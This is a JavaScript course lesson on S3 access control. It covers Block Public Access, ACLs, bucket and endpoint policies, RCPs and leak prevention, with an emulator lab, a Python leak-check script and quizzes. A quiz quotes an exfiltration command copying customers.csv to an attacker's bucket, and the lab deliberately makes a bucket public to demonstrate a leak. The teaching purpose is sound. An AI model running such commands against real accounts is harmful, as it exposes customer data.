/* Lesson 6.4: S3 access control (Block Public Access, Object Ownership, bucket, access point and endpoint
   policies, TLS), how real data leaks happen, and organisation-wide guardrails including RCPs. */
COURSE.addLessons('m06', [{
  id: 'm06-l4',
  num: '6.4',
  title: 'S3 access control, and how data leaks really happen',
  minutes: 60,
  label: 'Core',
  prereqs: ['m06-l1', 'm02-l2', 'm03-l5'],
  exam: ['1.1', '1.2', '1.3'],
  simple: `A new S3 bucket is private: Block Public Access is on and ACLs are switched off, so only the people and services your policies name can reach it. S3 decides every request with the IAM evaluation you learned in Module 2, plus its own layers: Block Public Access, the bucket policy, access point policies and VPC endpoint policies. Real leaks happen when someone removes a guardrail and adds one broad statement, so keep the guardrails at the organisation level and check every policy change automatically.`,
  analogy: {
    text: `Think of the locker room in a bank branch on FC Road. A branch rule says the locker room is never opened to the street (Block Public Access). Each locker has a register of who may open it (the bucket policy), staff badges say which lockers each person may touch (identity policies), and a department can get its own side door with its own register (an access point). The corridor from the office has a guard who lets you carry things only to the company's own lockers (the VPC endpoint policy), and head office sets rules no branch manager can override (SCPs and RCPs).`,
    limit: `A bank clerk would notice a stranger emptying a locker; S3 notices nothing. If a policy allows the internet, every request from the internet succeeds, instantly and at any volume, which is why the guardrails must be automatic.`
  },
  how: [
    `### Private by default
Since April 2023 every new bucket starts with two protections switched on. All four **{{term:Block Public Access}}** (BPA) settings are enabled, and **{{term:Object Ownership}}** is set to *Bucket owner enforced*, which disables access control lists (ACLs). With both in place, data leaves a bucket only through a policy someone wrote or a presigned URL someone signed (lesson 6.5). The four settings are independent:`,
    { type: 'table', caption: 'The four Block Public Access settings', head: ['Setting', 'What it does', 'Protects against'], rows: [
      ['BlockPublicAcls', 'Rejects requests that would add a public ACL to the bucket or an object.', 'An \`--acl public-read\` upload, or a script that "fixes" access with ACLs.'],
      ['IgnorePublicAcls', 'Ignores public ACLs that already exist.', 'Objects made public years ago.'],
      ['BlockPublicPolicy', 'Rejects a bucket or access point policy that grants public access.', 'Someone pasting \`"Principal": "*"\` with no condition.'],
      ['RestrictPublicBuckets', 'If a policy is public anyway, only AWS services and principals in the owner\'s account can use it.', 'A public policy that slipped in while BPA was off.']
    ] },
    `BPA can be set on an access point, a bucket, an account (all Regions at once) and, since November 2025, a whole organisation through an *Amazon S3 policy* in AWS Organizations, which turns all four settings on or off together. S3 applies the most restrictive combination, so a bucket cannot opt out of what its account or organisation enforces.

**Why ACLs stay off.** ACLs predate IAM. They grant access object by object to accounts or to groups such as *AllUsers* (the whole internet) and *AuthenticatedUsers* (anyone with any AWS account, which people misread as "our users"). With ACLs disabled the bucket owner owns every object, including uploads from other accounts, and only policies decide access. A request that carries an ACL fails with \`AccessControlListNotSupported\`; only \`bucket-owner-full-control\` is still accepted.

### How S3 decides a request
S3 uses the evaluation logic from {{lesson:m02-l2}}: an explicit deny anywhere wins, and at least one policy must allow. These are the layers that can take part:`,
    { type: 'diagram', id: 'm06-l4-d1', title: 'Every layer that can decide an S3 request', desc: 'The invoice service runs in a private subnet of kl-vpc with an IAM role whose identity policy is evaluated. Its GetObject request travels through the S3 gateway endpoint, where the endpoint policy is evaluated, then optionally through an access point with its own policy and Block Public Access settings, to the bucket kl-invoices-7f3a, where the bucket policy and Block Public Access apply and ACLs are disabled. For an object encrypted with SSE-KMS, S3 also needs the KMS key policy to allow the decrypt. Above them, AWS Organizations applies SCPs to the caller\'s account and RCPs to the bucket\'s account; these only cap access. An anonymous request from the internet is stopped by Block Public Access. IAM Access Analyzer watches the bucket and reports public or external access.', w: 5, h: 3,
      groups: [
        { label: 'kl-vpc · private subnet', from: [0, 1], to: [1, 1], kind: 'vpc' },
        { label: 'Amazon S3 · ap-south-1', from: [2, 1], to: [3, 1], kind: 'region' }
      ],
      nodes: [
        { id: 'org', label: 'AWS Organizations', sub: 'SCP caps the caller · RCP caps the bucket', icon: 'org', at: [2, 0] },
        { id: 'aa', label: 'IAM Access Analyzer', sub: 'reports public and external access', icon: 'monitor', at: [4, 0] },
        { id: 'app', label: 'Invoice service', sub: 'role: identity policy', icon: 'container', at: [0, 1], tone: 'accent' },
        { id: 'vpce', label: 'S3 gateway endpoint', sub: 'endpoint policy', icon: 'endpoint', at: [1, 1] },
        { id: 'ap', label: 'Access point (optional)', sub: 'own policy · BPA · VPC-only', icon: 'gateway', at: [2, 1] },
        { id: 'bucket', label: 'kl-invoices-7f3a', sub: 'bucket policy · BPA · ACLs off', icon: 'bucket', at: [3, 1], tone: 'accent' },
        { id: 'kms', label: 'KMS key', sub: 'key policy (SSE-KMS objects)', icon: 'key', at: [4, 1] },
        { id: 'anon', label: 'Anyone on the internet', sub: 'no credentials', icon: 'internet', at: [3, 2], tone: 'bad' }
      ],
      edges: [
        { from: 'app', to: 'vpce', label: 'GetObject' }, { from: 'vpce', to: 'ap' }, { from: 'ap', to: 'bucket' },
        { from: 'bucket', to: 'kms', label: 'Decrypt', style: 'dashed' },
        { from: 'org', to: 'bucket', label: 'caps', style: 'dotted' },
        { from: 'anon', to: 'bucket', label: 'blocked by BPA', style: 'dashed' },
        { from: 'aa', to: 'bucket', style: 'dotted' }
      ] },
    `For a \`GetObject\` from the invoice service, S3 considers the SCPs over the caller's account and the RCPs over the bucket's account, the endpoint policy if the request came through a VPC endpoint, BPA, the access point policy if one was used, the bucket policy, the caller's identity policy and, for an SSE-KMS object, the key policy. In one account an allow in the identity policy *or* the bucket policy is enough; across accounts both sides must allow ({{lesson:m02-l3}}).

### Bucket policies that do real work
The kl-invoices policy in the first example has three kinds of statement:
1. **Deny without TLS.** S3 endpoints still accept plain HTTP, so deny \`s3:*\` when \`aws:SecureTransport\` is \`false\`, and deny TLS older than 1.2 with \`s3:TlsVersion\`.
2. **Deny from the wrong place** (for internal data). \`aws:SourceVpce\` or \`aws:SourceVpc\` limit the bucket to your gateway endpoint. \`aws:SourceIp\` cannot do this: a request through an endpoint carries no public source address (the private one is in \`aws:VpcSourceIp\`). Exempt a break-glass role with \`aws:PrincipalArn\`, or you lock out your own administrators.
3. **Allow named principals on named prefixes.** The invoice service role gets \`s3:GetObject\` and \`s3:PutObject\` on \`invoices/*\`, nothing more.`,
    { type: 'widget', widget: 'iam-eval', preset: 'secure-transport', caption: 'Send the same request over HTTPS and over plain HTTP and watch which statement decides each one. Notice that the deny never grants anything: the HTTPS request still needs an allow.' },
    `### Access points and endpoint policies
An {{term:access point}} is a named entry to a bucket with its own policy, its own BPA settings and an optional *VPC-only* network origin. Finance, the catalogue team and an analytics account each get their own access point instead of sharing one bucket policy, which is limited to 20 KB. The bucket policy then delegates with one statement that allows requests arriving through access points owned by the account (\`s3:DataAccessPointAccount\`). Access points add no charge.

The gateway endpoint from {{lesson:m03-l5}} has its own {{term:endpoint policy}}, and it protects the other direction. The bucket policy keeps the wrong callers out of *your bucket*; the endpoint policy keeps *your network* away from the wrong buckets. Allowing S3 only on buckets owned by your organisation (\`aws:ResourceOrgID\`) stops a compromised instance from copying data to an attacker's bucket, a path BPA never sees.

### How real data leaks happen`,
    { type: 'table', caption: 'Leak patterns and the control that stops each one', head: ['What happened', 'Why nothing stopped it', 'The check that prevents it'], rows: [
      ['BPA switched off "for an hour" to share files, plus a public policy. Never undone.', 'One person could make both changes.', 'Organisation-level BPA; an SCP that denies BPA changes outside the security role.'],
      ['A bucket made public to host a website or product images.', 'Website hosting straight from S3 needs public reads.', 'CloudFront with OAC ({{lesson:m04-l3}}); BPA stays on.'],
      ['Access keys pushed to Git or built into a mobile app.', 'The bucket was private, but the keys were valid.', 'No long-term keys (roles, presigned URLs); GuardDuty S3 Protection; CloudTrail data events.'],
      ['An ACL grant to *AuthenticatedUsers*.', 'Every AWS account counts as authenticated.', 'ACLs disabled; IgnorePublicAcls.'],
      ['Read access granted to a vendor\'s account, which was later compromised.', 'The bucket was never "public", so public checks passed.', 'IAM Access Analyzer external access findings; an RCP that allows only your organisation.'],
      ['A compromised instance copied data to the attacker\'s bucket.', 'Requests to any bucket were allowed out.', 'An endpoint policy with \`aws:ResourceOrgID\`; no unfiltered NAT path.']
    ] },
    `Automate the checks on both sides of a deployment. In the pipeline, \`aws accessanalyzer check-no-public-access\` and \`validate-policy\` fail any change that would make a bucket public. Afterwards, {{term:IAM Access Analyzer}} reports buckets shared outside your organisation, Security Hub CSPM controls S3.1 (account BPA), S3.5 (TLS required) and S3.8 (bucket BPA) report drift, and {{term:Macie}} finds personal data, such as phone numbers and bank details, where it should not be.

### Organisation-wide guardrails, including RCPs
SCPs and {{term:RCP}}s never grant access; they cap it ({{lesson:m02-l2}}). An **SCP** limits the principals in your member accounts: "only the security role may change BPA, Object Ownership or bucket policies on kl-invoices-*". An **RCP** limits the resources in your member accounts whoever calls, including principals outside the organisation: "deny S3 access to anyone outside our organisation unless an AWS service calls on our behalf" and "deny any S3 request without TLS". Together they form a *data perimeter*: trusted identities, trusted resources, expected networks. RCPs do not apply to the management account, to service-linked roles or to AWS managed KMS keys, so keep workloads out of the management account.`
  ],
  examples: [
    {
      title: 'Lock down kl-invoices, then replay a leak and contain it',
      intro: `Everything below runs against AWS Emulator, so you can practise the incident safely. It creates kl-invoices-7f3a, shows the defaults, tries the classic leaks, applies the real policy, then replays the "BPA off for an hour" incident and its containment. In AWS, use your own bucket suffix.`,
      tabs: [
        { label: 'public-read.json', lang: 'json', file: 'public-read.json', code: `{
  "Version": "2012-10-17",
  "Statement": [{
    "Sid": "ShareWithTheAuditorQuickly",
    "Effect": "Allow",
    "Principal": "*",
    "Action": "s3:GetObject",
    "Resource": "arn:aws:s3:::kl-invoices-7f3a/*"
  }]
}` },
        { label: 'invoices-policy.json', lang: 'json', file: 'invoices-policy.json', code: `{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "DenyInsecureTransport",
      "Effect": "Deny",
      "Principal": "*",
      "Action": "s3:*",
      "Resource": ["arn:aws:s3:::kl-invoices-7f3a", "arn:aws:s3:::kl-invoices-7f3a/*"],
      "Condition": { "Bool": { "aws:SecureTransport": "false" } }
    },
    {
      "Sid": "DenyTlsOlderThan12",
      "Effect": "Deny",
      "Principal": "*",
      "Action": "s3:*",
      "Resource": ["arn:aws:s3:::kl-invoices-7f3a", "arn:aws:s3:::kl-invoices-7f3a/*"],
      "Condition": { "NumericLessThan": { "s3:TlsVersion": "1.2" } }
    },
    {
      "Sid": "InvoiceServiceOnInvoicesPrefix",
      "Effect": "Allow",
      "Principal": { "AWS": "arn:aws:iam::ACCOUNT_ID:role/kl-invoice-service" },
      "Action": ["s3:GetObject", "s3:PutObject"],
      "Resource": "arn:aws:s3:::kl-invoices-7f3a/invoices/*"
    }
  ]
}` },
        { label: 'AWS CLI', lang: 'bash', code: `export CURL_CA_BUNDLE=$AWS_CA_BUNDLE   # AWS Emulator only: trust its local certificate
BUCKET=kl-invoices-7f3a
ACCOUNT=$(aws sts get-caller-identity --query Account --output text)
OBJ=invoices/ST-PUN-0042/INV-2026-000187.txt
# Anonymous URL: path style on AWS Emulator, virtual-hosted style on AWS
URL=\${AWS_ENDPOINT_URL:+$AWS_ENDPOINT_URL/$BUCKET/$OBJ}
URL=\${URL:-https://$BUCKET.s3.ap-south-1.amazonaws.com/$OBJ}
aws s3api create-bucket --bucket $BUCKET --create-bucket-configuration LocationConstraint=ap-south-1 --query Location --output text
printf 'GST invoice INV-2026-000187 for ST-PUN-0042\\n' > invoice.txt
aws s3api put-object --bucket $BUCKET --key $OBJ --body invoice.txt --query ServerSideEncryption --output text

# 1. What a new bucket starts with
aws s3api get-public-access-block --bucket $BUCKET
aws s3api get-bucket-ownership-controls --bucket $BUCKET --query 'OwnershipControls.Rules[0].ObjectOwnership' --output text

# 2. The classic leaks are refused: public ACLs and a public bucket policy
aws s3api put-bucket-acl --bucket $BUCKET --acl public-read
aws s3api put-object --bucket $BUCKET --key $OBJ --body invoice.txt --acl public-read
aws s3api put-bucket-policy --bucket $BUCKET --policy file://public-read.json

# 3. The real policy: TLS 1.2 or later only, and one role on one prefix
aws iam create-role --role-name kl-invoice-service --assume-role-policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"Service":"ecs-tasks.amazonaws.com"},"Action":"sts:AssumeRole"}]}' --query Role.Arn --output text
sed "s/ACCOUNT_ID/$ACCOUNT/" invoices-policy.json > policy.json
aws s3api put-bucket-policy --bucket $BUCKET --policy file://policy.json
aws s3api get-bucket-policy-status --bucket $BUCKET
curl -s -o /dev/null -w 'anonymous GET: %{http_code}\\n' "$URL"

# 4. The incident: BPA switched off "for an hour" and a public policy added
aws s3api put-public-access-block --bucket $BUCKET --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=false,RestrictPublicBuckets=false
aws s3api put-bucket-policy --bucket $BUCKET --policy file://public-read.json
aws s3api get-bucket-policy-status --bucket $BUCKET --query PolicyStatus.IsPublic
curl -s -w 'anonymous GET: %{http_code}\\n' "$URL"

# 5. Containment: BPA back on. The public policy is still attached, but it no longer works
aws s3api put-public-access-block --bucket $BUCKET --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true
curl -s -o /dev/null -w 'anonymous GET: %{http_code}\\n' "$URL"
aws s3api get-bucket-policy-status --bucket $BUCKET --query PolicyStatus.IsPublic
aws s3api put-bucket-policy --bucket $BUCKET --policy file://policy.json
aws s3api get-bucket-policy-status --bucket $BUCKET --query PolicyStatus.IsPublic`, run: { id: 'm06-l4-lockdown', env: 'emulator', transcript: true } }
      ],
      after: `What to notice:
- **The defaults did the work.** All four BPA settings were on and Object Ownership was \`BucketOwnerEnforced\` without any configuration. Both ACL attempts failed, one on Block Public Access and one because the bucket accepts no ACLs at all; either protection alone would have stopped them.
- **BlockPublicPolicy rejected the public policy** with a message that names the setting. That is what an engineer sees when a guardrail does its job, and it is worth keeping in your runbook.
- **The real policy is not public** (\`IsPublic: false\`): it only denies, and allows one named role. The anonymous GET got 403.
- **The incident took two commands.** With two settings off, the public policy was accepted and an anonymous \`curl\` downloaded the invoice. That is a complete data leak.
- **RestrictPublicBuckets contained it at once.** The policy was still attached and S3 still called it public, yet anonymous reads failed again; then the real policy replaced it. In a real incident you would also read CloudTrail data events or server access logs to learn what was downloaded while the bucket was open.`
    },
    {
      title: 'A leak check that fails the build',
      intro: `Guardrails stop most leaks; checks catch the rest. This script is the kind of gate KiranaLoop runs in its pipeline before a policy change and again every night: IAM Access Analyzer judges each proposed bucket policy, and every live bucket is checked for BPA, ACLs, a public policy and a TLS rule. Before it ran, a second bucket, kl-product-images-7f3a, was set up the way a hurried website experiment leaves one: two BPA settings off and a public-read policy.`,
      tabs: [
        { label: 'proposed-images-policy.json', lang: 'json', file: 'proposed-images-policy.json', code: `{
  "Version": "2012-10-17",
  "Statement": [{
    "Sid": "ReadThroughOurEndpointOnly",
    "Effect": "Allow",
    "Principal": "*",
    "Action": "s3:GetObject",
    "Resource": "arn:aws:s3:::kl-product-images-7f3a/*",
    "Condition": { "StringEquals": { "aws:SourceVpce": "vpce-0a1b2c3d4e5f60718" } }
  }]
}` },
        { label: 'proposed-auditor-share.json', lang: 'json', file: 'proposed-auditor-share.json', code: `{
  "Version": "2012-10-17",
  "Statement": [{
    "Sid": "AuditorNeedsTheseToday",
    "Effect": "Allow",
    "Principal": "*",
    "Action": "s3:GetObject",
    "Resource": "arn:aws:s3:::kl-invoices-7f3a/audit/*"
  }]
}` },
        { label: 'leak_check.py', lang: 'python', code: `"""KiranaLoop S3 leak check: run it in the pipeline before a policy change, and every night after."""
import json
import pathlib
import sys

import boto3
from botocore.exceptions import ClientError

s3 = boto3.client('s3')
analyzer = boto3.client('accessanalyzer')
findings = []

# 1. Before deployment: judge every proposed bucket policy in the change
for path in sorted(pathlib.Path('.').glob('proposed-*.json')):
    result = analyzer.check_no_public_access(policyDocument=path.read_text(), resourceType='AWS::S3::Bucket')
    print(f'{path.name:<30} {result["result"]}')
    if result['result'] == 'FAIL':
        findings.append(f'{path.name}: {result["reasons"][0]["description"]}')

# 2. After deployment: check every bucket in the account
for name in sorted(b['Name'] for b in s3.list_buckets()['Buckets']):
    try:
        bpa = s3.get_public_access_block(Bucket=name)['PublicAccessBlockConfiguration']
        off = [setting for setting, on in bpa.items() if not on]
    except ClientError:
        off = ['all four']
    if off:
        findings.append(f'{name}: Block Public Access off: {", ".join(off)}')
    try:
        owner = s3.get_bucket_ownership_controls(Bucket=name)['OwnershipControls']['Rules'][0]['ObjectOwnership']
    except ClientError:
        owner = 'not set'
    if owner != 'BucketOwnerEnforced':
        findings.append(f'{name}: ACLs are enabled (Object Ownership: {owner})')
    try:
        statements = json.loads(s3.get_bucket_policy(Bucket=name)['Policy'])['Statement']
    except ClientError:
        findings.append(f'{name}: no bucket policy, so nothing denies plain HTTP')
        continue
    if s3.get_bucket_policy_status(Bucket=name)['PolicyStatus']['IsPublic']:
        findings.append(f'{name}: the bucket policy is PUBLIC')
    if not any(s['Effect'] == 'Deny' and 'aws:SecureTransport' in json.dumps(s.get('Condition', {})) for s in statements):
        findings.append(f'{name}: no Deny for aws:SecureTransport = false')

for finding in findings:
    print('FINDING', finding)
print(f'{len(findings)} finding(s): {"the build fails" if findings else "ok"}')
sys.exit(1 if findings else 0)`, run: { id: 'm06-l4-leakcheck', env: 'python', emulator: true, expectExit: 'nonzero', setup: `B=kl-product-images-7f3a
aws s3api create-bucket --bucket $B --create-bucket-configuration LocationConstraint=ap-south-1 > /dev/null
aws s3api put-public-access-block --bucket $B --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=false,RestrictPublicBuckets=false
aws s3api put-bucket-policy --bucket $B --policy '{"Version":"2012-10-17","Statement":[{"Sid":"PublicCatalogueImages","Effect":"Allow","Principal":"*","Action":"s3:GetObject","Resource":"arn:aws:s3:::kl-product-images-7f3a/*"}]}'` } }
      ],
      after: `What to notice:
- **Access Analyzer judges meaning, not syntax.** Both proposed policies say \`"Principal": "*"\`. The images policy passes because its only statement is pinned to one VPC endpoint; the auditor policy fails because nothing limits who can read \`audit/*\`.
- **kl-invoices-7f3a is clean** after the first example, while kl-product-images-7f3a produces three findings. The script exits 1, which fails the pipeline step, so the change never reaches an account.
- **This complements AWS's own detectors.** IAM Access Analyzer, Security Hub CSPM and AWS Config watch continuously without your code; a small gate like this belongs in CI, where it stops the change before anything is exposed.`
    }
  ],
  tryIt: [
    { type: 'predict', prompt: `A catalogue instance in a private subnet reaches S3 through the gateway endpoint, and the VPC has no NAT gateway. Its role allows \`s3:*\` on \`*\`. The endpoint policy allows S3 actions only when \`aws:ResourceOrgID\` is KiranaLoop's organisation. Malware on the instance runs \`aws s3 cp customers.csv s3://some-attacker-bucket/\` (a bucket in ap-south-1), and the attacker's bucket policy lets anyone write. What happens?`, options: [
      { text: 'Denied: nothing in the endpoint policy allows a bucket outside the organisation.', correct: true, why: 'The request travels through the endpoint, so S3 evaluates the endpoint policy too. The attacker\'s bucket belongs to another organisation, the endpoint policy does not allow it, and the request is implicitly denied, even though the identity policy and the attacker\'s bucket policy both allow it. A bucket in another Region would not use this endpoint, which is why the VPC must also have no unfiltered NAT path.' },
      { text: 'Allowed: the role allows s3:* and the destination bucket policy allows the write.', correct: false, why: 'Those two allows would be enough on the public endpoint. A request through a VPC endpoint must also be allowed by the endpoint policy.' },
      { text: 'Denied by Block Public Access on the attacker\'s bucket.', correct: false, why: 'The attacker controls that bucket and its BPA settings. KiranaLoop\'s BPA protects KiranaLoop\'s buckets, not the places data is sent to.' }
    ] },
    { type: 'widget', widget: 'iam-eval', preset: 'rcp-external-deny', prompt: `The preset attaches an RCP to KiranaLoop's production accounts that denies S3 access to principals outside the organisation. A vendor's role in another account has an identity policy that allows \`s3:GetObject\`, and the bucket policy grants that role read access. Predict the decision, run it, then change the caller to a role inside the organisation and run it again. Which policy decides each case?`, model: `The vendor's role is denied by the RCP's explicit deny, although its identity policy and the bucket policy both allow the read: an RCP caps what any principal can do to resources in member accounts. For the internal role the RCP's condition does not match, so the identity and bucket policies decide and the read is allowed. To work with a vendor safely, add that vendor's account to the RCP's exception on purpose, rather than relying on a bucket policy alone.` },
    { type: 'open', prompt: `Write the bucket policy statement that makes objects in kl-invoices-7f3a readable only through KiranaLoop's gateway endpoint vpce-0a1b2c3d4e5f60718, while the break-glass role kl-breakglass can still read them from anywhere. Then describe how you would roll it out without locking anyone out.`, checklist: [
      'A Deny statement with Principal "*" for s3:GetObject on arn:aws:s3:::kl-invoices-7f3a/*',
      'A StringNotEquals condition on aws:SourceVpce with the endpoint ID',
      'An exception for the break-glass role with aws:PrincipalArn (ArnNotLike) in the same statement',
      'The existing TLS deny and the allow for the invoice service kept in the policy',
      'A rollout plan: a copy bucket first, policy checks in the pipeline, and the root user as the last resort'
    ], model: `One Deny statement: Principal \`"*"\`, Action \`s3:GetObject\`, Resource \`arn:aws:s3:::kl-invoices-7f3a/*\`, with two conditions: \`StringNotEquals\` \`aws:SourceVpce\` = \`vpce-0a1b2c3d4e5f60718\`, and \`ArnNotLike\` \`aws:PrincipalArn\` = \`arn:aws:iam::111122223333:role/kl-breakglass\`. Conditions in one statement must all match, so the deny applies to requests that come from outside the endpoint *and* are not from the break-glass role. Keep the TLS deny and the allow for kl-invoice-service. Roll out on a copy bucket, check that the console, the pipeline role and the break-glass role still behave as expected, then deploy through the pipeline with \`validate-policy\` and \`check-no-public-access\`. If a policy ever locks everyone out, the account's root user can still delete it.` }
  ],
  mistakes: [
    { mistake: `Switching off Block Public Access at the account level so that one static website works.`, fix: `Serve the site through CloudFront with origin access control ({{lesson:m04-l3}}) and keep all four settings on everywhere. If a bucket truly must be public, give it its own account where that exception is visible and documented.` },
    { mistake: `Restricting a bucket with \`aws:SourceIp\` when the callers reach it through the gateway endpoint.`, fix: `A request through a VPC endpoint carries no public source address, so a public-IP condition never matches and the policy denies everything or nothing. Use \`aws:SourceVpce\` or \`aws:SourceVpc\` for endpoint traffic, and \`aws:SourceIp\` only for traffic from the internet.` },
    { mistake: `Applying a "deny everything not from our endpoint" statement to production with no exception.`, fix: `It also blocks the console, the CI role and the security team. Exempt a break-glass role with \`aws:PrincipalArn\`, test on a copy bucket first, and remember that the account's root user can still delete a bucket policy that locks everyone else out.` },
    { mistake: `Re-enabling ACLs (ObjectWriter) so that a distributor's account can upload files you can read.`, fix: `With Bucket owner enforced you already own every uploaded object. Grant the distributor's role \`s3:PutObject\` on its prefix in the bucket policy, and keep ACLs disabled.` },
    { mistake: `Treating \`IsPublic: false\` as "safe".`, fix: `A bucket can be private and still shared with an account you no longer trust. Review IAM Access Analyzer's external access findings, and use an RCP so that principals outside the organisation are denied whatever a bucket policy says.` }
  ],
  production: `### Access control for many buckets
- **Guardrails at the top.** Enforce BPA with an Amazon S3 policy at the organisation root, and add an SCP that denies \`s3:PutAccountPublicAccessBlock\`, \`s3:PutBucketPublicAccessBlock\` and \`s3:PutBucketOwnershipControls\` to everyone except the security role. No single engineer can then start the leak story.
- **A data perimeter with RCPs.** One RCP denies S3 access when \`aws:PrincipalOrgID\` is not KiranaLoop's organisation and \`aws:PrincipalIsAWSService\` is false; another denies requests without TLS. Test RCPs on one account, then an OU, then the root, watching CloudTrail for unexpected AccessDenied errors.
- **Checks in the pipeline and after it.** Run \`check-no-public-access\` and \`validate-policy\` on every policy change. Keep IAM Access Analyzer, Security Hub CSPM (S3.1, S3.5, S3.8) and AWS Config watching for drift, and point Macie at the buckets that may hold customer data, such as kl-invoices-*.
- **Audit trail.** CloudTrail data events record object-level reads and writes, which is how you answer "what was downloaded?" after an incident. They are charged per event, so enable them on sensitive buckets, not on every product-image read.
- **Cost and performance.** Policies, BPA and access points cost nothing and add no noticeable latency. Bucket policies are limited to 20 KB, so move per-team rules into access points long before you reach the limit.`,
  deeper: `### What S3 counts as "public"
S3 treats a bucket or access point policy as public unless every statement that allows a wildcard principal is pinned to fixed values of keys that say who or where, such as \`aws:PrincipalOrgID\`, \`aws:PrincipalAccount\`, \`aws:SourceAccount\`, \`aws:SourceArn\`, \`aws:SourceVpc\`, \`aws:SourceVpce\`, \`s3:DataAccessPointAccount\`, or \`aws:SourceIp\` with a narrow range. A wildcard in the value (\`o-*\`), a very wide IP range or a policy variable makes the statement public again. That is why the endpoint-pinned images policy passed in the second example and the auditor policy failed.

### Delegating to access points
A common pattern keeps the bucket policy short and moves application rules into access points. The bucket policy allows \`s3:*\` to \`{"AWS": "*"}\` with the condition \`s3:DataAccessPointAccount\` equal to the owning account; this is not public, because the condition pins the access point owner. Each access point policy then holds the real grants, such as the finance role reading \`invoices/*\` through kl-invoices-finance. Applications use the access point ARN, or its alias, wherever they would use the bucket name, and a VPC-only access point refuses requests from outside its VPC without any condition keys.

### Many human users
When hundreds of people from a corporate directory need different prefixes, S3 Access Grants map directory users and groups (through IAM Identity Center) to locations in S3 and hand out short-lived credentials, instead of one policy statement per person.

### Exam angle
"No bucket in any account may ever be public" points to organisation-level BPA, or account-level BPA protected by an SCP, not bucket-by-bucket settings. "Allow access only from our VPC" points to \`aws:SourceVpce\` or \`aws:SourceVpc\`, never \`aws:SourceIp\`. "Objects uploaded by another account cannot be read by the bucket owner" points to Object Ownership set to Bucket owner enforced.`,
  interview: {
    answer: `I layer the controls so that no single mistake exposes data. At the organisation level, Block Public Access is enforced with an S3 policy, an SCP stops anyone except the security role from changing it or Object Ownership, and an RCP denies principals outside our organisation and any request without TLS. ACLs stay disabled. Each bucket policy names its principals and prefixes, denies non-TLS traffic and, for internal data, requires our VPC endpoint, while the endpoint policy allows only our own buckets. Sharing goes through CloudFront with OAC or short presigned URLs, never a public bucket. Policy changes are checked with Access Analyzer in the pipeline, and Access Analyzer, Security Hub and Macie watch for drift and sensitive data.`,
    followups: [
      { q: 'An external auditor needs 40 invoice PDFs for two days. How do you share them?', a: 'Not by making anything public. Either create a role the auditor\'s AWS account can assume, limited to s3:GetObject on that prefix and protected with an external ID, or issue a presigned URL from a role session for each file when it is needed, with a short expiry. CloudTrail data events on the invoices bucket record every download.' },
      { q: 'Your new bucket policy requires aws:SourceVpce and now the console shows Access Denied for everyone. How do you recover, and what do you change?', a: 'Use the break-glass role if the policy exempts one; otherwise the account\'s root user can still delete the bucket policy. Then rewrite the deny with an aws:PrincipalArn exception for the break-glass role, test it on a copy bucket, and deploy it through the pipeline with a policy check.' }
    ]
  },
  recall: {
    line: 'Private by default (BPA on, ACLs off) → guardrails at the top (organisation BPA, SCP, RCP) → named principals and prefixes in bucket and access point policies → TLS-only and endpoint-only denies → Access Analyzer before and after every change.',
    cards: [
      { front: 'Which Block Public Access setting makes an existing public bucket policy stop working?', back: 'RestrictPublicBuckets: S3 ignores the public and cross-account access that the policy grants. BlockPublicPolicy only rejects new public policies.' },
      { front: 'Bucket policy or endpoint policy: which one stops an instance copying data to an attacker\'s bucket?', back: 'The endpoint policy, for example allowing only buckets whose aws:ResourceOrgID is your organisation. The bucket policy protects your bucket from the wrong callers; the endpoint policy protects your network from the wrong buckets.' },
      { front: 'What does an RCP not restrict?', back: 'Resources in the management account, service-linked roles and AWS managed KMS keys. And no RCP ever grants access.' }
    ]
  },
  quick: [
    { id: 'm06-l4-q1', type: 'single', stem: 'A developer runs `put-bucket-policy` with a statement that allows `"Principal": "*"` to read every object in a bucket created last week. What happens?', options: [
      { text: 'S3 rejects it with AccessDenied, because public policies are prevented by the BlockPublicPolicy setting.', correct: true, why: 'All four BPA settings are on for new buckets, and BlockPublicPolicy rejects any new policy that S3 judges public.' },
      { text: 'The policy is saved and every object becomes readable by anyone.', correct: false, why: 'That only happens after someone turns BlockPublicPolicy off, and RestrictPublicBuckets off, as in the incident replay.' },
      { text: 'The policy is saved but ignored, because ACLs are disabled.', correct: false, why: 'Object Ownership disables ACLs only; bucket policies are a separate mechanism and still work.' },
      { text: 'S3 returns MalformedPolicy, because "*" is not a valid principal.', correct: false, why: '"*" is valid syntax. It is the meaning, public access, that BPA blocks.' }
    ] },
    { id: 'm06-l4-q2', type: 'multi', stem: 'Which controls would have prevented the "BPA off for an hour, plus a public policy" incident from the example? Select all that apply.', options: [
      { text: 'Block Public Access enforced for the organisation with an Amazon S3 policy', correct: true, why: 'S3 applies the most restrictive setting, so turning it off on the bucket would have changed nothing.' },
      { text: 'An SCP that denies s3:PutBucketPublicAccessBlock to everyone except the security role', correct: true, why: 'The developer could not have switched the settings off in the first place.' },
      { text: 'Running check-no-public-access on policy changes in the pipeline', correct: true, why: 'The public policy would have failed the build, provided changes can only reach the account through the pipeline.' },
      { text: 'Turning on bucket versioning', correct: false, why: 'Versioning protects against overwrites and deletes; it does nothing to stop reads.' },
      { text: 'A lifecycle rule that moves invoices to Glacier Instant Retrieval', correct: false, why: 'Storage class changes cost, not who may read the object.' }
    ] },
    { id: 'm06-l4-q3', type: 'short', stem: 'Which global condition key, compared with `"false"` in a Deny statement, rejects every request to a bucket that does not use HTTPS?', accept: ['aws:SecureTransport', 'aws:securetransport', 're:^\\s*aws:securetransport\\s*$'], explain: '`aws:SecureTransport` is true for requests sent over TLS. A Deny with `"Bool": {"aws:SecureTransport": "false"}` blocks plain HTTP; add `s3:TlsVersion` to require TLS 1.2 or later.' }
  ],
  refs: [
    { title: 'Blocking public access to your Amazon S3 storage (Amazon S3 User Guide)', url: 'https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html' },
    { title: 'Controlling ownership of objects and disabling ACLs (Amazon S3 User Guide)', url: 'https://docs.aws.amazon.com/AmazonS3/latest/userguide/about-object-ownership.html' },
    { title: 'Resource control policies (AWS Organizations User Guide)', url: 'https://docs.aws.amazon.com/organizations/latest/userguide/orgs_manage_policies_rcps.html' }
  ]
}]);
